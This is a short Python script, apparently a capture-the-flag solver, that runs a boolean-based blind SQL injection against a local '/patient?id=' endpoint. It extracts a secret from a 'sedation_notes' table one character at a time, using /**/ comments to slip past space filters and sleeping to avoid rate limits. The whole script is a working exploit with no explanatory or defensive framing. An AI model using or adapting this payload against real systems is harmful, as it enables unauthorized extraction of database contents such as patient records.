import requests
import string
import time

BASE = "http://127.0.0.1:5000/patient?id="
CHARS = string.ascii_letters + string.digits + "_{}-"
MAX_LEN = 64

session = requests.Session()

def is_true(payload: str) -> bool:
    while True:
        r = session.get(BASE + payload, timeout=5)

        if r.status_code == 429:
            time.sleep(1.5)
            continue

        time.sleep(0.12)  # stay under 10 req/s
        return r.status_code == 200

flag = ""

for pos in range(1, MAX_LEN + 1):
    found = False
    for ch in CHARS:
        payload = (
            f"1/**/AND/**/"
            f"(SELECT/**/substr(secret,{pos},1)"
            f"/**/FROM/**/sedation_notes/**/LIMIT/**/1)='{ch}'--"
        )

        if is_true(payload):
            flag += ch
            print(flag)
            found = True
            if ch == "}":
                print(f"\n[+] Final flag: {flag}")
                raise SystemExit
            break

    if not found:
        print(f"\n[!] Stopped at position {pos}")
        break

print(f"\n[+] Recovered: {flag}")